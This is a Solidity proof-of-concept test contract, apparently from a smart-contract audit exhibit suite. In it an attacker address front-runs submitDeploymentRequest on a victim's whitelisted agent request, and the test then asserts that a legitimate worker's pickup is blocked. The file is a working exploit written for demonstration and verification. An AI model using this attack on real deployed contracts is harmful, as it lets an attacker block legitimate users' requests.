// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_509_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0x1234);
        address attacker = vm.addr(0xA77AC);
        address worker2 = vm.addr(0xB0B);
        address worker3 = vm.addr(0xCAFE);
        address userA = vm.addr(0x5555);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        blueprint.addWhitelistAddress(victim);

        bytes32 pidA = keccak256("probe-project");
        bytes32 pidB = keccak256("whitelist-project");

        bytes32 reqA = _createPlainRequest(userA, pidA);
        bytes32 reqB = _createWhitelistAgent(victim, pidB, 1);

        bytes memory dataA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidA, reqA
        );
        vm.startPrank(worker2);
        bool okBefore = _probe("workerPickup", address(blueprint), dataA);
        vm.stopPrank();
        assertTrue(okBefore, "legitimate pickup should succeed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        bytes memory dataB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidB, reqB
        );
        vm.startPrank(worker3);
        bool okAfter = _probe("workerPickup", address(blueprint), dataB);
        vm.stopPrank();
        assertFalse(okAfter, "fresh worker pickup should be blocked");
    }

    function _createPlainRequest(address user, bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposalA", "https://server");
    }

    function _createWhitelistAgent(address victim, bytes32 pid, uint256 tokenId)
        private
        returns (bytes32 reqId)
    {
        vm.prank(victim);
        reqId = blueprint.createAgentWithWhitelistUsers(
            pid, "proposalB", dummyAddress, "https://server", tokenId
        );
    }
}
